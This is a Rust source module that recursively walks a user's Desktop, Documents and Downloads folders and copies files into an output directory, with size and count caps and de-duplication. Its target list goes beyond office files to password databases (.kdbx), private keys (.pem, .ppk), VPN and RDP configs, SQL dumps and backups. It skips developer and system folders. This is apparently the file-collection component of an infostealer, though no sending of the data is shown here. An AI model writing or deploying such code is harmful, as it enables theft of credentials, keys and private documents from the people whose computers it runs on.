//! Document harvesting with size/count caps and de-duplication.

use std::path::Path;

use crate::paths;
use crate::util;

const EXTENSIONS: &[&str] = &[
    ".doc", ".docx", ".docm", ".xls", ".xlsx", ".xlsm", ".ppt", ".pptx", ".pdf", ".txt", ".csv",
    ".rtf", ".odt", ".key", ".pages", ".kdbx", ".ovpn", ".rdp", ".pem", ".ppk", ".sql", ".bak",
];

const SKIP_DIRS: &[&str] = &[
    "node_modules", ".git", "__pycache__", "venv", ".venv", "appdata", "$recycle.bin",
    "program files", "windows", ".cache", "site-packages",
];

pub fn extract(out_dir: &Path, max_bytes: u64, max_files: usize) -> usize {
    let roots = [
        (paths::desktop(), "Desktop"),
        (paths::documents(), "Documents"),
        (paths::downloads(), "Downloads"),
    ];
    extract_from(out_dir, &roots, max_bytes, max_files)
}

pub fn extract_from(out_dir: &Path, roots: &[(std::path::PathBuf, &str)], max_bytes: u64, max_files: usize) -> usize {
    let mut count = 0;
    let mut seen: Vec<(String, u64)> = Vec::new();
    'outer: for (root, label) in roots.iter() {
        if !root.is_dir() {
            continue;
        }
        let mut stack = vec![root.clone()];
        while let Some(dir) = stack.pop() {
            let entries = match std::fs::read_dir(&dir) {
                Ok(entries) => entries,
                Err(_) => continue,
            };
            for entry in entries.flatten() {
                let name = entry.file_name().to_string_lossy().to_string();
                let lower = name.to_lowercase();
                let path = entry.path();
                if path.is_dir() {
                    if !SKIP_DIRS.contains(&lower.as_str()) && !lower.starts_with('.') {
                        stack.push(path);
                    }
                    continue;
                }
                if !EXTENSIONS.iter().any(|e| lower.ends_with(e)) {
                    continue;
                }
                let size = entry.metadata().map(|m| m.len()).unwrap_or(0);
                if size > max_bytes {
                    continue;
                }
                if count >= max_files {
                    break 'outer;
                }
                if seen.iter().any(|(seen_name, seen_size)| seen_name == &lower && *seen_size == size) {
                    continue;
                }
                seen.push((lower, size));
                let relative = path.strip_prefix(&root).unwrap_or(&path);
                let destination = out_dir.join(label).join(relative);
                if destination.is_file() {
                    continue;
                }
                if util::copy_file(&path, &destination, max_bytes).is_some() {
                    count += 1;
                }
            }
        }
    }
    count
}
